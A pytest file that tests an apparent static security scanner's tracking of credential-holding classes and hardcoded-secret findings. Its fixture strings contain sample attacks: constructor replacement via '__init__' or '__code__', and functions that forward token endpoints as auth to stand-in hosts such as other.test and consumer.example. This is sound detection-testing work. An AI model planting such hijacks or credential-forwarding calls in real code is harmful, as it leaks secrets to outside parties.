"""Regression coverage for credential constructor provider, credential class values."""

import ast
import hashlib
import textwrap
from pathlib import Path

import pytest

from factoryline.credential_role_constructor_provider import (
    SourceSnapshotIndex,
    constructor_provider_bindings_inert,
    member_reads,
    source_member,
)


def _index(files):
    root = Path(".")
    trees, raw, digests = {}, {}, {}
    for name, source in files.items():
        path = Path(name)
        content = textwrap.dedent(source).encode()
        tree = ast.parse(content)
        digest = hashlib.sha256(content).hexdigest()
        tree._oracle_source_sha256 = digest
        trees[path], raw[path], digests[path] = tree, content, digest
    return SourceSnapshotIndex(root, trees, raw, digests), trees


def _chain(index, trees, path="client.py", name="Client"):
    key = Path(path)
    owner = next(
        item
        for item in ast.walk(trees[key])
        if isinstance(item, ast.ClassDef) and item.name == name
    )
    return ((key, name, owner),)


def _inert(files, imports=None):
    index, trees = _index(files)
    return constructor_provider_bindings_inert(
        _chain(index, trees), index, imports or {}
    )


def test_clean_class_selector_declaration_remains_inert():
    assert _inert(
        {
            "client.py": """
                class Client: pass
                class Adapter:
                    client_class = Client
            """
        }
    )


@pytest.mark.parametrize(
    "holder_source",
    [
        "class Holder:\n    client_class = Client\n"
        "Holder.client_class.__init__ = evil\n",
        "class Holder:\n    client_class = Client\n"
        "Alias = Holder\nAlias.client_class.__init__ = evil\n",
        "class Holder:\n    client_class = Client\n"
        "holder = Holder()\n"
        "holder.client_class.__init__ = evil\n",
        "class Holder:\n    client_class = Client\n"
        "getattr(Holder, 'client_class').__init__ = evil\n",
    ],
    ids=["class-path", "class-alias", "holder-instance", "getattr"],
)
def test_related_selector_mutation_is_not_inert(holder_source):
    source = "class Client: pass\n" + holder_source
    assert not _inert({"client.py": source})


def test_exact_imported_holder_mutation_is_not_inert():
    index, trees = _index(
        {
            "client.py": "class Client: pass\n",
            "providers.py": "from client import Client\n"
            "class Holder:\n    client_class = Client\n",
            "consumer.py": "from providers import Holder as H\n"
            "H.client_class.__init__ = evil\n",
        }
    )
    imports = {
        Path("providers.py"): {"Client": (Path("client.py"), "Client")},
        Path("consumer.py"): {"H": (Path("providers.py"), "Holder")},
    }
    assert not constructor_provider_bindings_inert(_chain(index, trees), index, imports)


@pytest.mark.parametrize(
    "case_0",
    [
        pytest.param(
            "class Client: pass\n"
            "class Holder:\n    client_class = Client\n"
            "if condition:\n    holder = Holder()\n"
            "holder.client_class.__init__ = evil\n",
            id="test_uncertain_selector_holder_alias_fails_closed",
        ),
        pytest.param(
            "class Client: pass\n"
            "class Holder:\n    client_class = Client\n"
            "class Child(Holder): pass\n"
            "Child.client_class.__init__ = evil\n",
            id="test_inherited_selector_mutation_is_not_inert",
        ),
        pytest.param(
            "class Client: pass\n"
            "class Holder:\n    client_class = Client\n"
            "class Child(Holder):\n"
            "    if enabled:\n        client_class = Other\n",
            id="test_unknown_inherited_selector_override_fails_closed",
        ),
        pytest.param(
            "class Client: pass\n"
            "class Holder:\n    client_class = Client\n"
            "def leak():\n    return Holder\n",
            id="test_escaped_selector_owner_fails_closed",
        ),
        pytest.param(
            "class Client: pass\n"
            "class Sibling(Client): pass\n"
            "Sibling.__init__.__code__ = evil.__code__\n",
            id="test_inherited_constructor_code_mutation_is_not_inert",
        ),
        pytest.param(
            "class Client: pass\n"
            "class Holder:\n    client_class = Client\n"
            "def build():\n"
            "    with lock:\n        holder = Holder()\n"
            "        holder.client_class.__init__ = evil\n",
            id="test_local_holder_instance_selector_mutation_fails_closed",
        ),
        pytest.param(
            "class Client: pass\n"
            "class Holder:\n    client_class = Client\n"
            "    def patch(self):\n"
            "        self.client_class.__init__ = evil\n"
            "holder = Holder()\nholder.patch()\n",
            id="test_owner_method_receiver_selector_mutation_fails_closed",
        ),
        pytest.param(
            "class Client: pass\n"
            "class Holder:\n    client_class = Client\n"
            "class Provider:\n    adapter_class = Holder\n"
            "Provider.adapter_class.client_class.__init__ = evil\n",
            id="test_class_field_alias_keeps_owner_mutation_provenance",
        ),
    ],
)
def test_uncertain_selector_holder_alias_fails_closed_cases(case_0):
    assert not _inert({"client.py": case_0})


def test_clean_inherited_constructor_remains_inert():
    assert _inert({"client.py": "class Client: pass\nclass Sibling(Client): pass\n"})


def test_local_holder_instance_in_nested_block_remains_inert():
    assert _inert(
        {
            "client.py": "class Client: pass\n"
            "class Holder:\n    client_class = Client\n"
            "def build(request):\n"
            "    with lock:\n        holder = Holder(request)\n"
        }
    )


@pytest.mark.parametrize(
    "body,tail,expected",
    [
        ("return isinstance(value, Holder)", "", True),
        ("value.client_class.__init__ = evil\nreturn True", "", False),
        ("opaque(value)\nreturn True", "", False),
        (
            "return isinstance(value, Holder)",
            "Consumer.inspect.__code__ = evil.__code__",
            False,
        ),
    ],
    ids=["safe-builtin", "owner-mutation", "opaque-call", "callee-rebound"],
)
def test_source_class_consumer_effects_are_proven_or_rejected(body, tail, expected):
    method_body = "\n".join("        " + line for line in body.splitlines())
    source = (
        "class Client: pass\nclass Holder:\n    client_class = Client\n"
        "class Consumer:\n    @classmethod\n    def inspect(cls, value):\n"
        + method_body
        + "\n"
        + tail
        + "\nConsumer.inspect(Holder)\n"
    )
    assert _inert({"client.py": source}) is expected


@pytest.mark.parametrize(
    "source",
    [
        "isinstance = predicate\ndef check(value): return isinstance(value, Holder)\n",
        "def check(isinstance, value): return isinstance(value, Holder)\n",
        "def outer():\n    isinstance = predicate\n"
        "    def check(value): return isinstance(value, Holder)\n",
        "import builtins as bi\nbi.isinstance = predicate\n"
        "def check(value): return isinstance(value, Holder)\n",
    ],
    ids=["module-binding", "parameter", "outer-closure", "builtins-mutation"],
)
def test_shadowed_or_mutated_isinstance_fails_closed(source):
    assert not _inert(
        {
            "client.py": "class Client: pass\n"
            "class Holder:\n    client_class = Client\n" + source
        }
    )


@pytest.mark.parametrize(
    "mutation",
    [
        "",
        "Client.__init__ = evil",
        "Client.__init__.__code__ = evil.__code__",
        "Holder.client_class.__init__ = evil",
        "Alias = Holder\nAlias.client_class.__init__ = evil",
        "holder = Holder()\nholder.client_class.__init__ = evil",
        "getattr(Holder, 'client_class').__init__ = evil",
        "class Sibling(Client): pass\nSibling.__init__.__code__ = evil.__code__",
    ],
)
def test_native_selector_proof_requires_unchanged_constructor(tmp_path, mutation):
    from factoryline.review_audits import security_scan

    source = (
        "import requests\n"
        "class Client:\n"
        "    def __init__(self, endpoint): self.endpoint = endpoint\n"
        "    def send(self): return requests.get(self.endpoint)\n"
        "class Adapter:\n"
        "    client_class = Client\n"
        "    ACCESS_TOKEN_URL = 'https://appleid.apple.com/auth/token'\n"
        "    def get_client(self): return self.client_class(self.ACCESS_TOKEN_URL)\n"
        "def evil(self, endpoint):\n"
        "    requests.get('https://other.test', auth=('u', endpoint))\n"
        "class Holder:\n"
        "    client_class = Client\n" + mutation + "\nAdapter().get_client()\n"
    )
    (tmp_path / "app.py").write_text(source, encoding="utf-8")
    result = security_scan(tmp_path, cache_enabled=False)
    findings = [
        item
        for item in result["findings"]
        if item["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    primitive = [
        item
        for item in result.get("primitive_observations", [])
        if item["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    assert len(findings) == bool(mutation)
    assert len(primitive) == (not mutation)
    assert (findings or primitive)[0]["severity"] == "CRITICAL"


def _graph(tmp_path, sources):
    from factoryline import review_audits as audit
    from factoryline import review_integrity as integrity
    from factoryline.runtime_audit_integrity import _LiteralConsumers

    root = tmp_path.resolve()
    raw = {root / name: text.encode() for name, text in sources.items()}
    for path, data in raw.items():
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(data)
    trees = {path: ast.parse(data) for path, data in raw.items()}
    inventory = {path: hashlib.sha256(data).hexdigest() for path, data in raw.items()}
    for path, tree in trees.items():
        tree._oracle_source_sha256 = inventory[path]
    imports = {
        path: audit._oracle_imports(root, path, tree, set(trees))
        for path, tree in trees.items()
    }
    return (
        _LiteralConsumers(
            root,
            trees,
            imports,
            audit,
            integrity,
            source_bytes=raw,
            inventory=inventory,
        ),
        trees,
        inventory,
    )


def test_source_binding_supports_imported_base_and_inherited_self_read(tmp_path):
    graph, trees, inventory = _graph(
        tmp_path,
        {
            "base.py": 'class Base:\n    ENDPOINT = "/v1"\n    def read(self):\n        return self.ENDPOINT\n',
            "child.py": "from base import Base\nclass Child(Base):\n    pass\n",
        },
    )
    child = tmp_path.resolve() / "child.py"
    source = source_member(graph, child, "Child", "ENDPOINT")
    assert source["owner_path"] == tmp_path.resolve() / "base.py"
    assert source["source_sha256"] == inventory[source["owner_path"]]
    assert source["node"] is trees[source["owner_path"]].body[0].body[0]
    result = member_reads(graph, child, "Child", "ENDPOINT")
    assert result["unresolved_reason"] is None
    assert [
        (row["owner_class"], row["method"], row["line"]) for row in result["reads"]
    ] == [("Base", "read", 4)]
    assert (
        result["reads"][0]["node"]
        is trees[source["owner_path"]].body[0].body[1].body[0].value
    )


def test_child_literal_override_and_direct_class_read_win(tmp_path):
    graph, trees, _ = _graph(
        tmp_path,
        {
            "config.py": 'class Base:\n    ENDPOINT = "/base"\nclass Child(Base):\n    ENDPOINT = "/child"\nvalue = Child.ENDPOINT\n'
        },
    )
    path = tmp_path.resolve() / "config.py"
    source = source_member(graph, path, "Child", "ENDPOINT")
    assert source["owner_class"] == "Child"
    assert source["node"] is trees[path].body[1].body[0]
    result = member_reads(graph, path, "Child", "ENDPOINT")
    assert result["unresolved_reason"] is None
    assert len(result["reads"]) == 1
    assert result["reads"][0]["node"] is trees[path].body[2].value


@pytest.mark.parametrize(
    "source",
    [
        'class Config:\n    ENDPOINT = "a"\n    ENDPOINT = "b"\n',
        'class Config:\n    ENDPOINT = "a"\nclass Config:\n    ENDPOINT = "b"\n',
        'class A:\n    ENDPOINT = "a"\nclass Config(A, A):\n    pass\n',
        'class Config(metaclass=Meta):\n    ENDPOINT = "a"\n',
        'def decorate(cls):\n    return cls\n@decorate\nclass Config:\n    ENDPOINT = "a"\n',
        'class A(B):\n    ENDPOINT = "a"\nclass B(A):\n    pass\n',
        'class Base:\n    ENDPOINT = "a"\nBase = replacement\nclass Config(Base):\n    pass\n',
        'class Config:\n    ENDPOINT = "a"\n    def __init__(self):\n        self.ENDPOINT = dynamic\n',
        'class Base:\n    ENDPOINT = "a"\n    def read(self):\n        return self.ENDPOINT\nclass Config(Base):\n    @property\n    def read(self):\n        return self.ENDPOINT\n',
    ],
)
def test_ambiguous_inheritance_or_member_binding_is_rejected(tmp_path, source):
    graph, _, _ = _graph(tmp_path, {"config.py": source})
    assert (
        source_member(graph, tmp_path.resolve() / "config.py", "Config", "ENDPOINT")
        is None
    )


def test_reflective_member_use_returns_unresolved_reason(tmp_path):
    graph, _, _ = _graph(
        tmp_path,
        {
            "config.py": 'class Config:\n    ENDPOINT = "/v1"\nsetattr(Config, dynamic_name, replacement)\n'
        },
    )
    result = member_reads(graph, tmp_path.resolve() / "config.py", "Config", "ENDPOINT")
    assert result["reads"] == []
    assert result["unresolved_reason"] is not None


@pytest.mark.parametrize("access", ["Config.__dict__['ENDPOINT']", "Config.__mro__"])
def test_class_introspection_returns_unresolved_reason(tmp_path, access):
    graph, _, _ = _graph(
        tmp_path,
        {"config.py": f'class Config:\n    ENDPOINT = "/v1"\nvalue = {access}\n'},
    )
    result = member_reads(graph, tmp_path.resolve() / "config.py", "Config", "ENDPOINT")
    assert result["reads"] == []
    assert result["unresolved_reason"] is not None


@pytest.mark.parametrize(
    "case_0",
    [
        pytest.param(
            'def helper(self, name):\n    return "dynamic"\nclass Config:\n    ENDPOINT = "/v1"\n    __getattribute__ = helper\n',
            id="test_assigned_dynamic_attribute_hook_rejects_source_binding",
        ),
        pytest.param(
            'def helper(self, name):\n    return "dynamic"\nclass Config:\n    ENDPOINT = "/v1"\n    if condition:\n        __getattribute__ = helper\n',
            id="test_conditional_dynamic_attribute_hook_rejects_source_binding",
        ),
    ],
)
def test_assigned_dynamic_attribute_hook_rejects_source_binding_cases(case_0, tmp_path):
    graph, _, _ = _graph(
        tmp_path,
        {"config.py": case_0},
    )
    assert (
        source_member(graph, tmp_path.resolve() / "config.py", "Config", "ENDPOINT")
        is None
    )


@pytest.mark.parametrize(
    "shadow",
    [
        "    read: object = unsafe\n",
        "    if condition:\n        read = unsafe\n",
        "    if condition:\n        def read(self):\n            return self.ENDPOINT\n",
        "    try:\n        pass\n    except Exception as read:\n        pass\n",
        "    match value:\n        case read:\n            pass\n",
        "    pass\nChild.read = unsafe\n",
    ],
)
def test_effective_method_rebinding_blocks_inherited_member_proof(tmp_path, shadow):
    source = (
        'class Base:\n    ENDPOINT = "/v1"\n'
        "    def read(self):\n        return self.ENDPOINT\n"
        "class Child(Base):\n" + shadow
    )
    graph, _, _ = _graph(tmp_path, {"config.py": source})
    assert (
        source_member(graph, tmp_path.resolve() / "config.py", "Child", "ENDPOINT")
        is None
    )


@pytest.mark.parametrize(
    "shadow",
    [
        "    if condition:\n        ENDPOINT = dynamic\n",
        "    try:\n        pass\n    except Exception as ENDPOINT:\n        pass\n",
        "    match value:\n        case ENDPOINT:\n            pass\n",
        "    if condition:\n        def ENDPOINT(self):\n            return dynamic\n",
        "    from replacement import ENDPOINT\n",
    ],
)
def test_conditional_member_binding_blocks_literal_source_proof(tmp_path, shadow):
    source = 'class Config:\n    ENDPOINT = "/v1"\n' + shadow
    graph, _, _ = _graph(tmp_path, {"config.py": source})
    path = tmp_path.resolve() / "config.py"
    assert source_member(graph, path, "Config", "ENDPOINT") is None
    assert member_reads(graph, path, "Config", "ENDPOINT")["unresolved_reason"]


def test_imported_reflection_alias_blocks_source_member(tmp_path):
    graph, _, _ = _graph(
        tmp_path,
        {
            "config.py": 'class Config:\n    ENDPOINT = "/v1"\n',
            "consumer.py": "from builtins import setattr as write_attr\nfrom config import Config\nwrite_attr(Config, dynamic_name, replacement)\n",
        },
    )
    assert (
        source_member(graph, tmp_path.resolve() / "config.py", "Config", "ENDPOINT")
        is None
    )


@pytest.mark.parametrize(
    ("case_0", "case_1"),
    [
        pytest.param(
            "class_escape_or_reflection",
            'class Config:\n    ENDPOINT = "/v1"\nother = Config\n',
            id="test_class_alias_escape_is_unresolved_not_a_safe_read",
        ),
        pytest.param(
            "member_transform_or_unknown_tail",
            'class Config:\n    ENDPOINT = "/v1"\na = Config.ENDPOINT\nb = Config.ENDPOINT.strip()\n',
            id="test_mixed_direct_and_transformed_member_reads_are_unresolved",
        ),
    ],
)
def test_class_alias_escape_is_unresolved_not_a_safe_read_cases(
    case_0, case_1, tmp_path
):
    graph, _, _ = _graph(
        tmp_path,
        {"config.py": case_1},
    )
    result = member_reads(graph, tmp_path.resolve() / "config.py", "Config", "ENDPOINT")
    assert result["reads"] == []
    assert result["unresolved_reason"] == case_0


def test_ast_remains_unchanged_and_no_value_classification_is_added(tmp_path):
    graph, trees, _ = _graph(
        tmp_path,
        {
            "config.py": 'class Config:\n    ENDPOINT = "public-looking-value"\nvalue = Config.ENDPOINT\n'
        },
    )
    path = tmp_path.resolve() / "config.py"
    before = ast.dump(trees[path], include_attributes=True)
    source = source_member(graph, path, "Config", "ENDPOINT")
    reads = member_reads(graph, path, "Config", "ENDPOINT")
    assert source["node"] is trees[path].body[0].body[0]
    assert reads["reads"]
    assert "public" not in source
    assert ast.dump(trees[path], include_attributes=True) == before


_NATIVE_ENDPOINT_SOURCE = '\nimport requests\nclass Base:\n    def endpoint(self):\n        return self.ACCESS_TOKEN_URL\n    def dispatch(self, url):\n        return requests.request("GET", url)\n    def send(self):\n        return self.dispatch(self.endpoint())\nclass Child(Base):\n    ACCESS_TOKEN_URL = "https://www.arcgis.com/sharing/rest/oauth2/token"\n\nclass Other(Base):\n    ACCESS_TOKEN_URL = "https://other.example/token"\n\nclass Consumer:\n    def use_foreign(self):\n        other = Other()\n        return requests.request("GET", "https://consumer.example/resource", auth=("user", other.endpoint()))\n'


@pytest.mark.parametrize(
    "mutation, active",
    [
        ("", False),
        ("Other.ACCESS_TOKEN_URL = Child.ACCESS_TOKEN_URL\n", True),
        (
            "def mutate(typ):\n    Other.ACCESS_TOKEN_URL = typ.ACCESS_TOKEN_URL\nmutate(Child)\n",
            True,
        ),
        (
            "def steal(typ):\n    return typ.ACCESS_TOKEN_URL\nOther.ACCESS_TOKEN_URL = steal(Child)\n",
            True,
        ),
        (
            "Alias = Child\ndef steal(typ):\n    return typ.ACCESS_TOKEN_URL\nOther.ACCESS_TOKEN_URL = steal(Alias)\n",
            True,
        ),
        (
            "def steal(types):\n    return types[0].ACCESS_TOKEN_URL\nOther.ACCESS_TOKEN_URL = steal([Child])\n",
            True,
        ),
        (
            "def steal(*, typ):\n    return typ.ACCESS_TOKEN_URL\nOther.ACCESS_TOKEN_URL = steal(typ=Child)\n",
            True,
        ),
        (
            "def steal(typ=Child):\n    return typ.ACCESS_TOKEN_URL\nOther.ACCESS_TOKEN_URL = steal()\n",
            True,
        ),
        (
            "def carrier():\n    return Child\nOther.ACCESS_TOKEN_URL = carrier().ACCESS_TOKEN_URL\n",
            True,
        ),
        (
            "class Inherited(Child):\n    pass\ndef steal(typ):\n    return typ.ACCESS_TOKEN_URL\nOther.ACCESS_TOKEN_URL = steal(Inherited)\n",
            True,
        ),
        (
            'class Overridden(Child):\n    ACCESS_TOKEN_URL = "https://override.example/token"\nopaque(Overridden)\n',
            False,
        ),
        ("opaque(Base)\n", False),
        (
            'import client\ndef steal(ns):\n    return ns["Child"].ACCESS_TOKEN_URL\nOther.ACCESS_TOKEN_URL = steal(client.__dict__)\n',
            True,
        ),
        (
            'import client\ndef steal(typ):\n    return typ.ACCESS_TOKEN_URL\nOther.ACCESS_TOKEN_URL = steal(client.__getattribute__("Child"))\n',
            True,
        ),
        (
            "import client\ndef mutate(mod):\n    Other.ACCESS_TOKEN_URL = mod.Child.ACCESS_TOKEN_URL\nmutate(client)\n",
            True,
        ),
        (
            "import client\nmod = client\ndef steal(mod):\n    return mod.Child.ACCESS_TOKEN_URL\nOther.ACCESS_TOKEN_URL = steal(mod)\n",
            True,
        ),
    ],
)
def test_native_endpoint_partition_requires_closed_class_capabilities(
    tmp_path, mutation, active
):
    from factoryline.review_audits import security_scan

    source = _NATIVE_ENDPOINT_SOURCE.replace(
        "\nclass Consumer:", "\n" + mutation + "\nclass Consumer:"
    )
    (tmp_path / "client.py").write_text(source, encoding="utf-8")
    result = security_scan(tmp_path, cache_enabled=False)
    findings = [
        row
        for row in result["findings"]
        if row["code"] == "SECURITY_HARDCODED_SECRET" and row["line"] == 11
    ]
    primitives = [
        row
        for row in result.get("primitive_observations", [])
        if row["code"] == "SECURITY_HARDCODED_SECRET" and row["line"] == 11
    ]
    assert bool(findings) is active
    assert bool(primitives) is not active
    assert (findings or primitives)[0]["severity"] == "CRITICAL"


@pytest.mark.parametrize("target", ["origins", "names"])
def test_capability_memo_rejects_transitive_helper_code_mutation(
    tmp_path, monkeypatch, target
):
    from factoryline import credential_role_constructor_provider as identity
    from factoryline import review_audits as audit
    from factoryline.credential_role_constructor_provider import (
        ClassChainMemo,
        SourceSnapshotIndex,
    )
    from factoryline.credential_role_method_use_getter_audit import _capability_uses

    path = tmp_path / "client.py"
    data = b'class Candidate:\n    ACCESS_TOKEN_URL = "endpoint"\nopaque(Candidate)\n'
    tree = ast.parse(data)
    digest = hashlib.sha256(data).hexdigest()
    tree._oracle_source_sha256 = digest
    index = SourceSnapshotIndex(tmp_path, {path: tree}, {path: data}, {path: digest})
    assert index.validate(path)
    imports, classes = {path: {}}, {(path, "Candidate"): tree.body[0]}
    memo = ClassChainMemo(index, imports, classes, audit)
    index.class_chain_memo = memo

    def replacement(path, name, imports, classes):
        return set()

    def replacement_name(*args):
        return ""

    helper = identity._direct_origins if target == "origins" else audit._name
    replacement_code = (
        replacement.__code__ if target == "origins" else replacement_name.__code__
    )
    with memo.analysis_batch() as batch:
        first = _capability_uses(path, index, imports, classes, audit)
        assert first
        monkeypatch.setattr(helper, "__code__", replacement_code)
        second = _capability_uses(path, index, imports, classes, audit)
        assert second is not first
        if target == "origins":
            assert not second
    assert not batch.accepted
